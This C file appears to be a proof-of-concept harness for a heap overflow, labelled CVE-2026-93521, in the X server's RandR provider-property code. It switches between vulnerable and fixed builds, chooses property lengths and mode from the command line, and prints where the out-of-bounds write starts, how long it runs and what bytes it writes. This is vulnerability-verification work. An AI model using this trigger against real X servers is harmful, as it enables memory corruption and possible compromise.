/* Driver for CVE-2026-93521 pinned-function harness.
 * The only server-derived values are struct layouts/constants from pinned
 * 21.1.24 headers; RRChangeProviderProperty is verbatim from fn-*.inc.
 * Scaffold helpers (property lookup/create/destroy, event delivery) are local
 * stubs and are marked as such in PROVENANCE.md. */
#include <stdio.h>
#include <stdlib.h>
#include <stdint.h>
#include <string.h>
#include <limits.h>

typedef int Bool;
typedef unsigned long Atom;
typedef int INT32;
#define TRUE 1
#define FALSE 0
#define None 0
#define Success 0
#define BadMatch 1
#define BadAlloc 2
#define BadValue 3
#define MAXINT INT_MAX
#define PropModeReplace 0
#define PropModeAppend 1
#define PropModePrepend 2

/* randrstr.h:94-110 of the pinned 21.1.24 tree, field-for-field. */
typedef struct _rrPropertyValue {
    Atom type;
    short format;
    long size;
    void *data;
} RRPropertyValueRec, *RRPropertyValuePtr;

typedef struct _rrProperty {
    struct _rrProperty *next;
    Atom propertyName;
    Bool is_pending;
    Bool range;
    Bool immutable;
    int num_valid;
    INT32 *valid_values;
    RRPropertyValueRec current, pending;
} RRPropertyRec, *RRPropertyPtr;

typedef void *ScreenPtr;
typedef struct _rrProvider {
    uint32_t id;
    ScreenPtr pScreen;
    RRPropertyPtr properties;
    Bool pendingProperties;
} RRProviderRec, *RRProviderPtr;

typedef Bool (*RRProviderSetPropertyProc)(ScreenPtr, RRProviderPtr, Atom,
                                          RRPropertyValuePtr);
typedef struct { RRProviderSetPropertyProc rrProviderSetProperty; } rrScrPrivRec, *rrScrPrivPtr;
static rrScrPrivRec scr_priv;
static rrScrPrivPtr rrGetScrPriv(ScreenPtr pScreen)
{ (void) pScreen; return &scr_priv; }

typedef struct { unsigned long milliseconds; } TimeRec, *TimePtr;
static TimeRec currentTime;
typedef struct { int type; int subCode; uint32_t provider; int state; Atom atom;
                 unsigned long timestamp; } xRRProviderPropertyNotifyEvent;
typedef struct { int type; } xEvent;
static int RREventBase;
static int RRNotify;
static int RRNotify_ProviderProperty;
static int PropertyNewValue;
static void RRDeliverPropertyEvent(ScreenPtr s, xEvent *e)
{ (void) s; (void) e; }

/* Local stubs: only the property list is exercised; no X server is started. */
static RRPropertyPtr RRQueryProviderProperty(RRProviderPtr p, Atom a)
{
    RRPropertyPtr q;
    for (q = p->properties; q; q = q->next)
        if (q->propertyName == a)
            return q;
    return NULL;
}

static RRPropertyPtr RRCreateProviderProperty(Atom a)
{
    RRPropertyPtr p = (RRPropertyPtr) calloc(1, sizeof(*p));
    if (p)
        p->propertyName = a;
    return p;
}

static void RRDestroyProviderProperty(RRPropertyPtr p)
{
    if (!p)
        return;
    free(p->current.data);
    free(p->pending.data);
    free(p);
}

#ifdef WRAP_ARENA
/* Layout experiment: put every malloc in a prefilled arena so bytes past the
 * logical allocation are observable. Sink arithmetic is untouched. */
#define ARENA_BYTES (1u << 20)
static unsigned char *arena;
static size_t arena_off;
void *__real_malloc(size_t);
void __real_free(void *);

void *__wrap_malloc(size_t n)
{
    void *p;
    if (!arena) {
        arena = (unsigned char *) __real_malloc(ARENA_BYTES);
        if (!arena)
            return NULL;
        memset(arena, 0x5a, ARENA_BYTES);
    }
    arena_off = (arena_off + 15u) & ~(size_t) 15u;
    if (arena_off + n > ARENA_BYTES)
        return NULL;
    p = arena + arena_off;
    arena_off += n;
    return p;
}

void __wrap_free(void *p)
{
    if (arena && (unsigned char *) p >= arena &&
        (unsigned char *) p < arena + ARENA_BYTES)
        return;
    __real_free(p);
}
#endif

#ifdef FIXED
#include "fn-fixed.inc"
#else
#include "fn-vuln.inc"
#endif

int
main(int argc, char **argv)
{
    RRProviderRec provider;
    RRPropertyPtr prop;
    unsigned char *old_data, *new_data;
    unsigned long S, L;
    unsigned pat;
    int mode, ret, b = 4;
    size_t i, alloc, old_off, write_end, overflow;

    if (argc < 3) {
        fprintf(stderr, "usage: %s OLD_LEN NEW_LEN [MODE 0=replace/1=append/2=prepend] [PAT]\n", argv[0]);
        return 2;
    }
    S = strtoul(argv[1], NULL, 0);
    L = strtoul(argv[2], NULL, 0);
    mode = (argc > 3) ? atoi(argv[3]) : PropModePrepend;
    pat = (argc > 4) ? (unsigned) strtoul(argv[4], NULL, 0) : 0x41u;

    memset(&provider, 0, sizeof(provider));
    old_data = (unsigned char *) malloc(S * (size_t) b);
    if (!old_data && S)
        return 1;
    for (i = 0; i < S * (size_t) b; i++)
        old_data[i] = (unsigned char) (pat + (i & 3u));

    prop = (RRPropertyPtr) calloc(1, sizeof(*prop));
    if (!prop)
        return 1;
    prop->propertyName = 1;
    prop->current.type = 42;
    prop->current.format = 32;
    prop->current.size = (long) S;
    prop->current.data = old_data;
    provider.properties = prop;

    new_data = (unsigned char *) malloc(L * (size_t) b);
    if (!new_data && L)
        return 1;
    memset(new_data, 0x7a, L * (size_t) b);

    alloc = (S + L) * (size_t) b;
    old_off = (mode == PropModePrepend) ? S * (size_t) b : 0;
#ifdef FIXED
    if (mode == PropModePrepend)
        old_off = L * (size_t) b;
#endif
    write_end = (mode == PropModeReplace) ? L * (size_t) b :
                (old_off + S * (size_t) b);

#ifdef WRAP_ARENA
    {
        /* The function makes exactly one malloc: the sink allocation. */
        size_t sink_off = (arena_off + 15u) & ~(size_t) 15u;
        unsigned char *buf;
        ret = RRChangeProviderProperty(&provider, 1, 42, 32, mode, L,
                                       new_data, FALSE, FALSE);
        buf = arena + sink_off;
        overflow = (write_end > alloc) ? write_end - alloc : 0;
        printf("RET=%d MODE=%d S=%lu L=%lu PAT=0x%02x ALLOC=%zu PROP_SIZE=%ld\n",
               ret, mode, S, L, pat, alloc, prop->current.size);
        printf("SINK=%p OLD_OFF=%zu WRITE_END=%zu OVERFLOW_START=%zu OVERFLOW_LEN=%zu\n",
               (void *) buf, old_off, write_end, alloc, overflow);
        if (overflow) {
            unsigned char first = buf[alloc];
            unsigned char last = buf[write_end - 1];
            unsigned char exp_first = old_data[alloc - old_off];
            unsigned char exp_last = old_data[write_end - 1 - old_off];
            printf("FIRST=0x%02x LAST=0x%02x EXPECT_FIRST=0x%02x EXPECT_LAST=0x%02x MATCH=%s\n",
                   first, last, exp_first, exp_last,
                   (first == exp_first && last == exp_last) ? "YES" : "NO");
        }
        else {
            printf("OVERFLOW=NONE MATCH=YES\n");
        }
    }
#else
    ret = RRChangeProviderProperty(&provider, 1, 42, 32, mode, L,
                                   new_data, FALSE, FALSE);
    printf("RET=%d MODE=%d S=%lu L=%lu PAT=0x%02x ALLOC=%zu PROP_SIZE=%ld "
           "OLD_OFF=%zu WRITE_END=%zu\n",
           ret, mode, S, L, pat, alloc, prop->current.size, old_off, write_end);
#endif
    return 0;
}
